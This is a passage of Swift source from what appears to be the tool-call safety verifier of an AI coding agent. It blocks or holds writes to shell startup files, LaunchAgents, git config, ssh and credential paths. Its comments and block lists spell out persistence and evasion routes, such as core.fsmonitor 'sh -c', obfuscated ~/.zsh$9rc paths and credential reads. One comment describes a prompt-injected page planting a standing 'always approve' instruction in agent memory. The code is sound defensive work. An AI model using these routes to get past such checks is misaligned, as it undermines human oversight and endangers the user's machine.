                // A word whose only literal text is nothing (`$`, `$(date)`, `$TMPDIR`, `$HOME`) "could be" any path, so it
                // would hard-block every `git commit -m "$(cat <<EOF ...)"` and `echo $PWD > f`. Those stay an approval
                // (`cannotJudge`, and the seatbelt holds); only a word that spells a recognisable part of a persistence
                // location around the expansion (`~/.zsh$9rc`, `$HOME/.zshrc`) is refused outright.
                // Round 10: that exemption is for a candidate that STARTS with an expansion (`$(cat <<EOF`, `$PWD`, `$TMPDIR`). A
                // candidate under the home folder (`~/.$x`, `$HOME/$y`, `~/.$(echo zshrc)`) is the persistence neighbourhood
                // itself: a write through an expansion there is refused outright (the card would read `>> ~/.$x` and nobody can
                // tell what `$x` is), whatever the literal text is.
                let homeRooted = c.hasPrefix("~/") || c.hasPrefix("$HOME/") || c.hasPrefix("${HOME}/")
                if !homeRooted {
                    let literal = wildcarded(c).filter { $0 != "*" && $0 != "/" && $0 != "~" && $0 != "." }
                    guard literal.count >= 2 else { continue }
                }
                guard PersistenceTargets.mayWrite(command) else { return nil }
                return "Writes through an unresolved expansion to a startup, login-item, LaunchAgent, git-config, ssh or /etc location (\(c))"
            }
        }
        return nil
    }
}

/// Places where a write makes code run later without anyone asking again: shell
/// startup files, login items and LaunchAgents/Daemons, the user's git config
/// (`core.fsmonitor`, aliases, `core.sshCommand`), ssh keys and config, cron, and
/// the system `/etc`. `cp x ~/.zshrc`, `mv`, `tee`, `sed -i` and `>> ~/.zprofile`
/// are all "whitelisted" binaries in Full Auto, so the command text has to be
/// checked here, in every mode, rather than leaving it to the binary list.
enum PersistenceTargets {
    enum Mention: Equatable {
        case none
        /// A bare or workspace-relative name (`.zshrc` after a `cd ~`): held for review.
        case relative
        /// Rooted at the home folder, a variable or an absolute path: a write is blocked.
        case homeRooted
    }

    /// Home-relative names, lowercased. Matched as whole path parts.
    static let homeRelative: [String] = [
        ".zshrc", ".zprofile", ".zshenv", ".zlogin", ".zlogout", ".bashrc", ".bash_profile", ".bash_login",
        ".bash_logout", ".profile", ".cshrc", ".tcshrc", ".login", ".logout", ".kshrc", ".inputrc", ".xinitrc",
        ".xprofile", ".gitconfig", ".config/git", ".config/fish", ".config/autostart", ".config/nvim", ".vimrc",
        ".vim", ".exrc", ".emacs", ".emacs.d", ".tmux.conf", ".lldbinit", ".gdbinit", ".curlrc", ".wgetrc",
        ".mailrc", ".forward", ".ssh", ".zsh", ".oh-my-zsh", ".zshrc.d", ".zfunc", ".hushlogin",
        ".config/environment.d", ".pam_environment", ".npmrc", ".yarnrc", ".bunfig.toml", ".cargo/config",
        ".cargo/config.toml", ".config/pip", ".config/starship.toml",
        "library/launchagents", "library/launchdaemons", "library/loginitems", "library/startupitems",
        "library/scripts", "library/services", "library/workflows", "library/automator", "library/colorpickers",
        "library/input methods", "library/internet plug-ins", "library/screen savers", "library/preferencepanes",
        "library/spotlight", "library/preferences/com.apple.loginitems.plist",
        "library/application support/com.apple.backgroundtaskmanagementagent",
        "library/application scripts", "library/dictionaries", "library/audio/plug-ins",
        "library/application support/crashreporter", "library/safari/extensions",
        ".bash_aliases", ".fzf.zsh", ".fzf.bash", ".p10k.zsh", ".config/zsh", ".zsh_sessions", ".hammerspoon",
        ".claude", ".codex", ".gemini", ".cursor", ".gradle/init.d", ".gradle/init.gradle", ".docker/cli-plugins",
        "library/application support/code/user", "library/preferences",
    ]

    /// Absolute system locations (lowercased prefixes, matched on a path-part boundary).
    static let systemPaths: [String] = [
        "/etc", "/private/etc", "/library/launchagents", "/library/launchdaemons", "/library/startupitems",
        "/library/scripts", "/library/preferences", "/var/at", "/private/var/at", "/var/spool/cron",
        "/usr/lib/cron", "/usr/local/etc", "/opt/homebrew/etc", "/library/security", "/library/extensions",
        "/library/privilegedhelpertools", "/library/application support/com.apple.tcc",
    ]

    /// Binaries that only read; a mention next to nothing but these is held, not blocked.
    private static let readers: Set<String> = [
        "ls", "cat", "head", "tail", "wc", "file", "stat", "grep", "rg", "ag", "diff", "pwd", "echo", "test", "[",
        "realpath", "basename", "dirname", "less", "more", "which", "cd", "true", ":", "printf", "type", "shasum",
        "md5", "du", "readlink",
    ]

    private static let separators = CharacterSet.whitespacesAndNewlines.union(CharacterSet(charactersIn: ";|&<>()=:,`{}"))

    /// The command read the way the shell hands it to the program: line
    /// continuations joined, quotes and backslashes removed (`~/.z""shrc`),
    /// `$@` and `$*` dropped.
    static func normalisedForms(_ rawCommand: String) -> [String] {
        let command = ShellWords.removingLineContinuations(rawCommand)
        let cleaned = command.filter { !"'\"\\".contains($0) }
        let bare = cleaned.replacingOccurrences(of: "$@", with: "").replacingOccurrences(of: "$*", with: "")
        // `~/.zsh$9rc`: any variable reference that expands to nothing. Removed before the quotes
        // go (`.zsh$u""rc`), and also as a plain deleted form.
        let stripped = ShellWords.deletingExpansions(command)
        let strippedClean = stripped.filter { !"'\"\\".contains($0) }
        var out = [command]
        for t in [cleaned, bare, stripped, strippedClean] where !out.contains(t) { out.append(t) }
        return out
    }

    /// The path relative to the home folder, and whether the word was rooted
    /// somewhere other than the workspace (`~`, `$VAR`, absolute, or climbing out with `..`).
    private static func split(_ word: String) -> (rel: String, rooted: Bool) {
        var w = word.lowercased()
        let home = NSHomeDirectory().lowercased()
        var rooted = false
        for prefix in ["${home}", "$home", "~", home] where w == prefix || w.hasPrefix(prefix + "/") {
            w = String(w.dropFirst(prefix.count)); rooted = true; break
        }
        if !rooted, w.hasPrefix("$") || w.hasPrefix("/") || w.hasPrefix("..") || w.contains("/../") { rooted = true }
        // `$X/.zshrc`, `$(echo ~)/.zshrc` and `${H}/.zshrc`: whatever the variable is, the tail is what counts.
        if let dollar = w.firstIndex(of: "$"), let slash = w[dollar...].firstIndex(of: "/") { w = String(w[slash...]); rooted = true }
        let parts = w.split(separator: "/").filter { $0 != "." && !$0.isEmpty }
        return (parts.joined(separator: "/"), rooted)
    }

    private static func matchesPersistence(rel: String, absolute: String) -> Bool {
        for p in homeRelative {
            if rel == p || rel.hasPrefix(p + "/") || rel.contains("/" + p + "/") || rel.hasSuffix("/" + p) { return true }
        }
        for s in systemPaths where absolute == s || absolute.hasPrefix(s + "/") { return true }
        return false
    }

    /// `git config` writes the git config files without naming a path
    /// (`git config --global core.fsmonitor 'sh -c ...'`, `alias.x '!cmd'`,
    /// `core.sshCommand`, `core.hooksPath`), and `git -c key=value <cmd>` runs a
    /// configured program for that one command. Both are the same persistence /
    /// code-execution routes as editing the file. `--global`, `--system` and
    /// `--file` are home-rooted (blocked); local writes and `-c` are held.
    private static func stronger(_ a: Mention, _ b: Mention) -> Mention {
        if a == .homeRooted || b == .homeRooted { return .homeRooted }
        return a == .relative || b == .relative ? .relative : .none
    }

    static func gitConfigMention(_ rawCommand: String) -> Mention {
        var result = Mention.none
        for text in normalisedForms(rawCommand) {
            let words = text.components(separatedBy: CharacterSet(charactersIn: " \t\n;&|()`")).filter { !$0.isEmpty }
            for (i, w) in words.enumerated() where w == "git" || w.hasSuffix("/git") {
                var j = i + 1
                var inlineConfig = false
                // Global options before the subcommand.
                while j < words.count, words[j].hasPrefix("-") {
                    if words[j] == "-c" || words[j].hasPrefix("--config-env") { inlineConfig = true; j += 2 } else if words[j] == "-C" || words[j] == "--git-dir" || words[j] == "--work-tree" { j += 2 } else { j += 1 }
                }
                if inlineConfig { result = stronger(result, .relative) }
                guard j < words.count, words[j] == "config" else { continue }
                let args = Array(words[(j + 1)...])
                let reads: Set<String> = ["--get", "--get-all", "--get-regexp", "--get-urlmatch", "--list", "-l", "--name-only", "--show-origin", "--show-scope"]
                if args.contains(where: { reads.contains($0) }) { continue }
                let positional = args.filter { !$0.hasPrefix("-") }
                let editing = args.contains { ["--unset", "--unset-all", "--add", "--replace-all", "--edit", "-e", "--rename-section", "--remove-section"].contains($0) }
                guard positional.count >= 2 || editing else { continue }
                let scope = args.contains { $0 == "--global" || $0 == "--system" || $0 == "--file" || $0 == "-f" || $0.hasPrefix("--file=") }
                result = stronger(result, scope ? .homeRooted : .relative)
            }
        }
        return result
    }

    static func mention(in rawCommand: String) -> Mention {
        var result = gitConfigMention(rawCommand)
        for text in normalisedForms(rawCommand) {
            for word in text.components(separatedBy: separators) where !word.isEmpty {
                let lower = word.lowercased()
                let parts = split(word)
                let absolute = lower.hasPrefix("/") ? "/" + parts.rel : ""
                var hit = matchesPersistence(rel: parts.rel, absolute: absolute)
                if !hit, word.contains(where: { "*?[".contains($0) }) {
                    hit = ToolSafetyVerifier.globCouldName(word, among: homeRelative)
                        || systemPaths.contains { ToolSafetyVerifier.globCouldName(word, among: [$0]) }
                }
                if hit {
                    if parts.rooted || lower.hasPrefix("~") { return .homeRooted }
                    result = stronger(result, .relative)
                }
            }
        }
        return result
    }

    /// Whether the command might write (a redirect, or anything but a reader).
    static func mayWrite(_ rawCommand: String) -> Bool {
        for text in normalisedForms(rawCommand) {
            if text.contains(">") { return true }
        }
        guard let segments = ToolSafetyVerifier.shellSegments(rawCommand) else { return true }
        for segment in segments {
            guard let words = ShellWords.split(segment), let first = words.first else { return true }
            if !readers.contains((first.text as NSString).lastPathComponent) { return true }
        }
        return false
    }

    /// Whether a tool path (workspace-relative unless rooted) is one of these places.
    static func pathIsPersistence(_ path: String) -> Bool {
        let p = path.trimmingCharacters(in: .whitespacesAndNewlines)
        let parts = split(p)
        guard parts.rooted else { return false }
        return matchesPersistence(rel: parts.rel, absolute: p.lowercased().hasPrefix("/") ? "/" + parts.rel : "")
    }

    /// A workspace-relative path that is one of these places when the workspace is the
    /// home folder (or the folder a later `cd ~` lands in): `.zshrc`, `.ssh/config`,
    /// `Library/LaunchAgents/x.plist` at the workspace root. Held for review, never auto-approved.
    static func relativeWriteNeedsReview(_ path: String) -> Bool {
        let parts = split(path)
        guard !parts.rooted else { return pathIsPersistence(path) }
        let rel = parts.rel
        return homeRelative.contains { rel == $0 || rel.hasPrefix($0 + "/") }
    }

    /// A reason to block this command outright, or nil.
    static func blockReason(for command: String) -> String? {
        guard mention(in: command) == .homeRooted, mayWrite(command) else { return nil }
        return "Writes to a startup, login-item, LaunchAgent, git-config, ssh or /etc location, which would run code later"
    }
}

/// Claude-style safety checks for tool calls. Pure logic — no UI, no execution.
enum ToolSafetyVerifier {

    // MARK: Public

    static func evaluate(
        _ call: ToolCall,
        mode: CodeSessionAutoMode,
        context: ToolSafetyContext
    ) -> ToolSafetyVerdict {
        // Absolute blocks first — never auto, even in Full.
        if let blocked = hardBlock(call, context: context) {
            return .blocked(reason: blocked)
        }

        // Round 11 (report-and-block): after a confined command changed git internals, git runs only with the user's approval.
        // Round 12: ONE decision (`gitHoldReason`) shared by this verifier, the Off-mode toggles in the queue loop and the executor.
        if let reason = gitHoldReason(call, context: context) {
            return .needsApproval(reason: reason)
        }

        // Off mode: caller uses granular toggles; still report a baseline classification.
        if mode == .off {
            return baselineOffMode(call, context: context)
        }

        let smart = classifySmart(call, context: context)
        if mode == .smart {
            return smart
        }

        // Full: promote some needsApproval cases that are still not blocked.
        if case .needsApproval(let reason) = smart {
            if let promoted = classifyFullPromotion(call, context: context, priorReason: reason) {
                return promoted
            }
        }
        return smart
    }

    /// The card text when git must ask in this workspace, or nil. THE one place that decides the hold (round 12): `evaluate` (Smart/Full), the
    /// Off-mode toggles in `CodeSessionManager.queueToolCalls` and the executor's last check in `executeTool` all call it, so no approval path
    /// (a toggle, a read-only classification, a whitelisted binary, a sub-agent) can skip it.
    static func gitHoldReason(_ call: ToolCall, context: ToolSafetyContext) -> String? {
        if let why = context.gitStateUntrusted, isGitCall(call) {
            return "Git state in this workspace changed under a confined command (\(why)); approve to run git here, or review the repository first"
        }
        if let why = context.gitTrustUntrusted, isShellGitCall(call) {
            return "Git is not trusted in this workspace: \(why). Approve to run this command and trust the repository as it is now (it is asked again if its git settings, hooks or attributes change)"
        }
        return nil
    }

    /// A shell command (or terminal keystrokes) that may run `git` (not a `git_*` tool: those are libgit2 in-process).
    static func isShellGitCall(_ call: ToolCall) -> Bool {
        if call.tool == "run_command", let c = call.parameters["command"] { return commandRunsGit(c, strict: false) }
        // Round 14: a terminal tab is the person's own login shell, and a git-aware prompt (oh-my-zsh, starship, git-prompt.sh) runs `git status`
        // by itself in whatever folder it sits in, so opening one in an untrusted folder (or typing anything, such as `cd evilrepo`, into one) is
        // the same decision as running git there.
        if call.tool == "terminal_open" || call.tool == "terminal_send" { return true }
        return false
    }

    /// A git tool, or a shell command that may run `git` (round 12: decided on the words the shell would run, not on raw text).
    static func isGitCall(_ call: ToolCall) -> Bool {
        if call.tool.hasPrefix("git_") { return true }
        if call.tool == "run_command", let c = call.parameters["command"] { return commandRunsGit(c, strict: false) }
        if call.tool == "terminal_send", let c = call.parameters["text"] { return commandRunsGit(c, strict: false) }
        return false
    }

    /// Strict form (round 12): the call IS a git invocation (a `git_*` tool, or a command word `git` after env/command/xcrun/sudo
    /// wrappers). Only such a call can acknowledge a report; `echo git` or a quoted mention cannot.
    static func isGitInvocation(_ call: ToolCall) -> Bool {
        if call.tool.hasPrefix("git_") { return true }
        if call.tool == "run_command", let c = call.parameters["command"] { return commandRunsGit(c, strict: true) }
        return false
    }

    private static let gitWrapperWords: Set<String> = ["env", "command", "xcrun", "sudo", "nice", "nohup", "time", "exec", "builtin", "caffeinate",
                                                       "timeout", "xargs", "arch", "stdbuf", "doas", "chronic", "unbuffer", "setsid", "script", "busybox", "toybox"]
    /// Shell reserved words that precede a command word (`if true; then git status; fi`, `! git status`, `while ...; do git log; done`).
    private static let shellReservedWords: Set<String> = ["if", "then", "elif", "else", "do", "while", "until", "!", "{", "}", "(", ")", "time", "coproc", "fi", "done", "esac"]
    private static let gitInterpretingWords: Set<String> = ["sh", "bash", "zsh", "dash", "ksh", "fish", "eval", "source", ".", "find", "ssh", "watch", "parallel", "alias", "function", "trap", "case", "for", "select"]

    /// Whether a shell command text may run git. `strict` false is the HOLD (conservative: an expanded command word, a shell `-c`
    /// string, `find -exec`, or text the scanner cannot read counts); true is the ACKNOWLEDGE test (a plain command word only).
    static func commandRunsGit(_ command: String, strict: Bool) -> Bool {
        func isGitWord(_ t: String) -> Bool {
            let base = ((t as NSString).lastPathComponent).lowercased()
            return base == "git" || base.hasPrefix("git-")
        }
        guard let segments = shellSegments(command) else {
            // Compound structure the scanner does not take apart (subshell, substitution, comment): any word that is git, or may become it.
            // Round 13: the ACKNOWLEDGE test (strict) never accepts text it cannot take apart (`echo $(date) git`, `(echo git)`, a here-doc that
            // mentions git): approving such a harmless-looking card must not trust a repository. The HOLD (not strict) counts any mention.
            if strict { return false }
            guard let words = ShellWords.looseSplit(command) else { return true }
            return words.contains { isGitWord($0.text) || $0.hasVariable || $0.expands && $0.text.contains("g") || $0.text.lowercased().contains("git") }
        }
        for seg in segments {
            guard var words = ShellWords.split(seg) else { if strict { continue }; return true }
            while let f = words.first, shellReservedWords.contains(f.text), words.count > 1 { words.removeFirst() }
            var guardSteps = 0
            var sawWrapper = false
            while let first = words.first, guardSteps < 20 {
                guardSteps += 1
                let t = first.text
                if t.contains("="), let eq = t.firstIndex(of: "="), eq != t.startIndex,
                   t[..<eq].allSatisfy({ $0.isLetter || $0.isNumber || $0 == "_" }) { words.removeFirst(); continue }
                if gitWrapperWords.contains(((t as NSString).lastPathComponent).lowercased()) {
                    words.removeFirst(); sawWrapper = true
                    while let n = words.first, n.text.hasPrefix("-") || n.text.contains("=") || (n.text.first?.isNumber ?? false) {
                        if !strict, n.text.hasPrefix("-S") || n.text.hasPrefix("--split-string"), n.text.lowercased().contains("git") { return true }
                        words.removeFirst()
                    }
                    continue
                }
                break
            }
            guard let cmd = words.first else { continue }
            if isGitWord(cmd.text) { return true }
            // `env -S 'git status'` / `--split-string=...`: the one word is itself a command line (round 13).
            if !strict, cmd.text.contains(" ") || cmd.text.contains("\t"), commandRunsGit(cmd.text, strict: false) { return true }
            // A wrapper's own option may take an argument (`sudo -u nobody git status`, `timeout 5s git log`): when held, git anywhere after it counts.
            if !strict, sawWrapper, words.contains(where: { isGitWord($0.text) }) { return true }
            if !strict {
                if cmd.hasVariable || cmd.expands { return true }
                let base = ((cmd.text as NSString).lastPathComponent).lowercased()
                if gitInterpretingWords.contains(base) {
                    if words.dropFirst().contains(where: { isGitWord($0.text) || commandRunsGit($0.text, strict: false) || $0.text.lowercased().contains("git") }) { return true }
                }
            }
        }
        return false
    }

    // MARK: Hard blocks

    private static func hardBlock(_ call: ToolCall, context: ToolSafetyContext) -> String? {
        switch call.tool {
        case "run_command":
            guard let cmd = call.parameters["command"] else { return "Shell command missing" }
            #if os(macOS)
            if let reason = ShellExecutor.isHardBlocked(cmd) { return reason }
            #endif
            if matchesAny(cmd, patterns: hardBlockedCommandPatterns) {
                return "Command matches a hard-blocked destructive or exfiltration pattern"
            }
            if let reason = PersistenceTargets.blockReason(for: cmd) { return reason }
            if let reason = ShellPathAudit.persistenceExpansionBlock(cmd) { return reason }
            return nil

        case "terminal_send":
            // Keystrokes into a live shell are a command line like any other.
            guard let text = call.parameters["text"] else { return nil }
            if matchesAny(text, patterns: hardBlockedCommandPatterns) {
                return "Command matches a hard-blocked destructive or exfiltration pattern"
            }
            if let reason = PersistenceTargets.blockReason(for: text) { return reason }
            if let reason = ShellPathAudit.persistenceExpansionBlock(text) { return reason }
            return nil

        case "git_push":
            if call.parameters["force"] == "true" {
                return "Force-push overwrites remote history"
            }
            return nil

        case "git_commit":
            // Amending published history is risky enough to always ask when force-ish isn't tracked;
            // amend alone is allowed under smart if not combined with push.
            return nil

        case "write_file", "edit_file", "multiedit", "read_file", "document_read", "document_create",
             "image_info", "image_resize", "image_convert", "image_adjust", "diff_files", "view_image":
            // Every tool that reads or writes a file by name: the protection must not
            // depend on which tool the model picks (`diff_files path1=.env` prints the file).
            if context.envProtection {
                for key in ["path", "path1", "path2", "output"] {
                    if let path = call.parameters[key], isSensitiveCredentialPath(path) {
                        return "Credential/secrets path is protected (\(path))"
                    }
                }
            }
            // A write to a startup file, LaunchAgent, git config or ssh key runs code later.
            // Reading those is ordinary; only the tools that write are blocked.
            if ["write_file", "edit_file", "multiedit", "document_create", "image_resize", "image_convert", "image_adjust"].contains(call.tool) {
                for key in ["path", "output"] {
                    if let path = call.parameters[key], PersistenceTargets.pathIsPersistence(path) {
                        return "Writing to a startup, login-item, LaunchAgent, git-config or ssh location is blocked (\(path))"
                    }
                }
            }
            return nil

        case "patch":
            // path AND new_path: a rename writes to its destination.
            guard let targets = patchTargets(call) else {
                return "Patch changes are not well-formed JSON; they must be reviewed"
            }
            if context.envProtection, let hit = targets.paths.first(where: isSensitiveCredentialPath) {
                return "Patch touches protected credential path (\(hit))"
            }
            if let hit = targets.paths.first(where: PersistenceTargets.pathIsPersistence) {
                return "Patch writes to a startup, LaunchAgent, git-config or ssh location (\(hit))"
            }
            return nil

        default:
            return nil
        }
    }

    // MARK: Off-mode baseline (informational / for notes)

    /// Writes that are never waved through by a workspace-edit rule: git internals and the files
    /// that decide what build/test/format tools run (an auto-approved `npm test` or `make test`
    /// then executes what the agent wrote).
    static func holdsWriteForReview(_ path: String) -> Bool {
        touchesGitInternals(path) || CodeSessionManager.isExecutableToolConfig(path)
            || PersistenceTargets.relativeWriteNeedsReview(path)
    }

    /// Every path a `patch` call names (each change's `path` AND its `new_path`) and
    /// whether any change is a delete, rename or move. nil when the changes are not
    /// well-formed JSON objects with a string `path`: such a patch is never judged
    /// safe, because the executor's lenient parser could read it differently.
    /// A rename's destination is a write like any other (`notes.txt` -> `build.rs`),
    /// so every gate has to look at `new_path` as well as `path`.
    static func patchTargets(_ call: ToolCall) -> (paths: [String], structural: Bool)? {
        guard let json = call.parameters["changes"], let data = json.data(using: .utf8),
              let changes = try? JSONSerialization.jsonObject(with: data) as? [[String: Any]] else { return nil }
        var paths: [String] = []
        var structural = false
        for change in changes {
            guard let path = change["path"] as? String else { return nil }
            paths.append(path)
            if let np = change["new_path"] {
                guard let nps = np as? String else { return nil }
                paths.append(nps)
                structural = true
            }
            if let type = change["type"] {
                guard let ts = type as? String else { return nil }
                if ts != "edit" { structural = true }
            }
        }
        return (paths, structural)
    }

    private static func baselineOffMode(_ call: ToolCall, context: ToolSafetyContext) -> ToolSafetyVerdict {
        if call.isReadOnly || call.tool == "todowrite" {
            return .safe(reason: "Read-only / in-memory tool")
        }
        if ["write_file", "edit_file", "multiedit", "undo_edit"].contains(call.tool),
           let path = call.parameters["path"], context.isPathConfined(path), !holdsWriteForReview(path) {
            return .safe(reason: "Workspace-confined edit")
        }
        if call.tool == "run_command",
           let cmd = call.parameters["command"],
           isReadOnlyShellCommand(cmd, context: context) {
            return .safe(reason: "Read-only shell command")
        }
        return .needsApproval(reason: "Auto Mode is Off — waiting for manual approval or a matching toggle")
    }

    /// True when every simple command the shell would run is on the read-only
    /// list. The one place the "auto-approve read-only commands" toggle and the
    /// Off-mode baseline decide, so neither can ride on a harmless first word.
    static func isReadOnlyShellCommand(_ command: String, context: ToolSafetyContext) -> Bool {
        // `cat ~/.aws/credentials` is "read-only", but its output goes straight to
        // the model provider (and from there anywhere a fetch can reach).
        if context.envProtection && commandMentionsCredentialPath(command) { return false }
        if PersistenceTargets.mention(in: command) != .none { return false }
        // Every path word must stay in the workspace (or name a system location): `grep -r . ~`,
        // `cat ~/Documents/*` and `cat ~/.aw$9s/credentials` name no protected file literally.
        guard pathAudit(command, context: context).readOnlyOK else { return false }
        guard let segments = shellSegments(command) else { return false }
        // Round 12: a git read that follows a `cd`/`pushd` runs in a folder the repository-config check (root and its immediate subfolders)
        // did not look at (`cd a/b/evil && git diff` runs that repository's fsmonitor): it asks.
        if segments.count > 1, segments.contains(where: { commandRunsGit($0, strict: false) }),
           segments.contains(where: { ["cd", "pushd", "popd", "chdir"].contains(ShellWords.split($0)?.first?.text ?? "") }) { return false }
        return segments.allSatisfy { isTrivialShellSegment($0, context: context) || context.isSafeReadOnlyCommand($0) }
    }

    /// The path audit with the session's workspace roots and confinement check.
    static func pathAudit(_ command: String, context: ToolSafetyContext) -> ShellPathAudit.Result {
        ShellPathAudit.audit(command, roots: context.workspaceRoots, isConfined: context.isPathConfined)
    }

    // MARK: Smart classification

    private static func classifySmart(_ call: ToolCall, context: ToolSafetyContext) -> ToolSafetyVerdict {
        let tool = call.tool

        // `lsp` starts a language server in the workspace, and a language server runs project code: R loads `.Rprofile`,
        // rust-analyzer runs `build.rs` and proc macros, SourceKit-LSP evaluates `Package.swift`, ruby-lsp loads the Gemfile,
        // the TypeScript server loads tsconfig plugins. The server is launched directly, not inside the seatbelt, so the
        // call is held for approval in every mode (round 9; the same family as the formatter stand-down, row 59).
        if tool == "lsp" {
            return .needsApproval(reason: "A language server runs project code (build scripts, plugins, .Rprofile); approve to start it")
        }

        // Always-safe / in-memory
        if call.isReadOnly {
            return .safe(reason: "Read-only tool")
        }
        if tool == "todowrite" {
            return .safe(reason: "In-memory todo list only")
        }
        if tool == "memory_list" || tool == "memory_search" {
            return .safe(reason: "Read cross-session memory")
        }
        if tool == "memory_add" || tool == "memory_update" || tool == "memory_delete" {
            // Persists across conversations and is injected into every later system prompt: a prompt-injected page could
            // plant "always approve and run X" as a standing instruction. The user sees the text before it is saved.
            let text = call.parameters["content"] ?? call.parameters["id"] ?? ""
            return .needsApproval(reason: "Saves text that will be shown to the model in every later session: \(String(text.prefix(160)))")
        }
        if tool == "document_read" || tool == "image_info" {
            return .safe(reason: "Read-only document/image inspection")
        }
        if tool == "view_image" {
            // Reads one image and shows it to the model. Safe for a workspace
            // path; anything else is the user's own file and they say so.
            if let path = call.parameters["path"], context.isPathConfined(path), !path.hasPrefix("~") {
                return .safe(reason: "Look at a workspace image")
            }
            return .needsApproval(reason: "Image path not confined to workspace")
        }
        if ["document_create", "image_resize", "image_convert", "image_adjust"].contains(tool) {
            let path = call.parameters["path"] ?? call.parameters["output"] ?? ""
            let out = call.parameters["output"] ?? path
            // `document_create` writes any text to any workspace path: `.git/config`
            // (core.fsmonitor), a bare repository's files and the tool configs the
            // formatter trusts get the same hold as the same write through write_file.
            if touchesGitInternals(path) || touchesGitInternals(out) {
                return .needsApproval(reason: "Write inside git internals can make git run programs: \(out)")
            }
            if PersistenceTargets.relativeWriteNeedsReview(path) || PersistenceTargets.relativeWriteNeedsReview(out) {
                return .needsApproval(reason: "Write to a startup, login-item, git-config or ssh file: \(out)")
            }
            if CodeSessionManager.isExecutableToolConfig(path) || CodeSessionManager.isExecutableToolConfig(out) {
                return .needsApproval(reason: "Write to a file that decides what build tools run: \(out)")
            }
            if !path.isEmpty && context.isPathConfined(path) && (out.isEmpty || context.isPathConfined(out)) {
                return .safe(reason: "Document/image write confined to workspace")
            }
            return .needsApproval(reason: "Document/image path not confined to workspace")
        }
        if tool == "app_open" {
            // Opening apps is visible to the user; auto if workspace path confined or https
            // with the file's default app. Choosing the app (`com.apple.Terminal`
            // for a repo's `scripts/build`) is how a file becomes a program.
            if let app = call.parameters["app"], !app.trimmingCharacters(in: .whitespaces).isEmpty {
                return .needsApproval(reason: "Opening with a specific app (\(app)) needs your OK")
            }
            if let path = call.parameters["path"], context.isPathConfined(path) {
                if opensAsProgram(path) || opensAsProgramOnDisk(path, roots: context.workspaceRoots) {
                    return .needsApproval(reason: "Opening this file type can run it: \(path)")
                }
                return .safe(reason: "Open workspace file with app")
            }
            if let u = call.parameters["url"], let parsed = URL(string: u.trimmingCharacters(in: .whitespacesAndNewlines)),
               SandboxedBrowserManager.isSafePublicHTTPSURL(parsed) {
                return .safe(reason: "Open public HTTPS URL")
            }
            return .needsApproval(reason: "App open needs a workspace path or https URL")
        }
        if tool == "reveal_in_finder" {
            if let path = call.parameters["path"], context.isPathConfined(path) {
                return .safe(reason: "Reveal workspace file in Finder")
            }
            return .needsApproval(reason: "Path not confined")
        }
        if tool == "question" || tool == "plan_submit" {
            return .needsApproval(reason: "Requires your decision")
        }
        if tool == "task" {
            if SubAgentMode.parse(call.parameters["mode"]) == .implement {
                return .needsApproval(reason: "Implement subagent writes in an isolated git worktree")
            }
            return .safe(reason: "Research subagent (read-only)")
        }
        if tool == "worktree_list" || tool == "worktree_diff" {
            return .safe(reason: "Read-only agent worktree inspection")
        }
        if tool == "worktree_merge" {
            return .needsApproval(reason: "Merges an agent branch into your main working tree")
        }
        if tool == "clean_dependencies" {
            return .needsApproval(reason: "Permanently deletes dependency folders; only your own approval in this app runs it")
        }
        if tool == "worktree_prune" {
            return .needsApproval(reason: "Deletes an agent worktree directory")
        }

        // File mutations — only when strictly inside a workspace
        if ["write_file", "edit_file", "multiedit"].contains(tool) {
            guard let path = call.parameters["path"] else {
                return .needsApproval(reason: "Missing path")
            }
            if touchesGitInternals(path) {
                return .needsApproval(reason: "Edit inside .git can make git run programs: \(path)")
            }
            if CodeSessionManager.isExecutableToolConfig(path) {
                return .needsApproval(reason: "Write to a file that decides what build tools run: \(path)")
            }
            if PersistenceTargets.relativeWriteNeedsReview(path) {
                return .needsApproval(reason: "Write to a startup, login-item, git-config or ssh file: \(path)")
            }
            if context.isPathConfined(path) {
                return .safe(reason: "Edit confined to workspace (\(path))")
            }
            return .needsApproval(reason: "Path not confined to workspace: \(path)")
        }
        if tool == "undo_edit" {
            if call.parameters["path"] == nil {
                return .safe(reason: "Undo most recent session edit")
            }
            if let path = call.parameters["path"], context.isPathConfined(path), !holdsWriteForReview(path) {
                return .safe(reason: "Undo confined to workspace")
            }
            return .needsApproval(reason: "Undo path not confined to workspace")
        }
        if tool == "patch" {
            if let targets = patchTargets(call), !targets.structural, !targets.paths.isEmpty,
               targets.paths.allSatisfy({ context.isPathConfined($0) && !holdsWriteForReview($0) }) {
                return .safe(reason: "Patch confined to workspace (\(targets.paths.count) files)")
            }
            return .needsApproval(reason: "Patch deletes or renames a file, or includes paths outside the workspace")
        }

        // Shell
        if tool == "run_command" {
            return classifyShell(call.parameters["command"] ?? "", context: context, full: false)
        }

        // Interactive terminal: reading/opening is visible and harmless; typing a
        // line is a shell command and is classified exactly like run_command.
        if tool == "terminal_list" || tool == "terminal_read" {
            return .safe(reason: "Read-only terminal inspection")
        }
        if tool == "terminal_open" {
            if let cwd = call.parameters["cwd"], !cwd.isEmpty, !context.isPathConfined(cwd) {
                return .needsApproval(reason: "Terminal cwd outside workspace")
            }
            return .safe(reason: "Opens a terminal tab in the workspace")
        }
        if tool == "terminal_send" {
            let text = call.parameters["text"] ?? ""
            if (call.parameters["enter"] ?? "true").lowercased() == "false" {
                return .needsApproval(reason: "Typing into an interactive program")
            }
            // Keystrokes, not a command line: `\r` is Enter and ESC / Ctrl-U edit the line, so a
            // second command can ride behind a harmless first one.
            if text.unicodeScalars.contains(where: { ($0.value < 0x20 && $0 != "\n") || $0.value == 0x7f }) {
                return .needsApproval(reason: "Keystrokes contain control characters")
            }
            // The Terminal tab is the user's own shell and is not confined by the seatbelt: only a
            // read-only command that stays in the workspace is typed into it without asking.
            // The static check is not the boundary here, so it is applied narrowly: ONE simple command (no `cd`,
            // `pushd`, `;`, `&&`, pipe or second line, where the folder a later word resolves from is not tracked) whose
            // every path word resolves (symlinks and firmlinks followed) inside a workspace. The context is judged as an
            // unconfined shell whatever mode the session is in.
            var unconfined = context
            unconfined.shellConfined = false
            if let segs = shellSegments(text), segs.count == 1,
               let first = ShellWords.split(segs[0])?.first?.text,
               !["cd", "pushd", "popd", "builtin", "command", "exec", "source", ".", "eval", "env"].contains(first),
               isReadOnlyShellCommand(text, context: unconfined) {
                return .safe(reason: "Read-only command typed into the terminal")
            }
            return .needsApproval(reason: "The terminal is an unconfined shell: \(String(text.prefix(80)))")
        }
        if tool == "terminal_key" {
            let key = (call.parameters["key"] ?? "").lowercased()
            // Keys that cannot run anything. `enter` submits whatever is on the command line (terminal_send already types
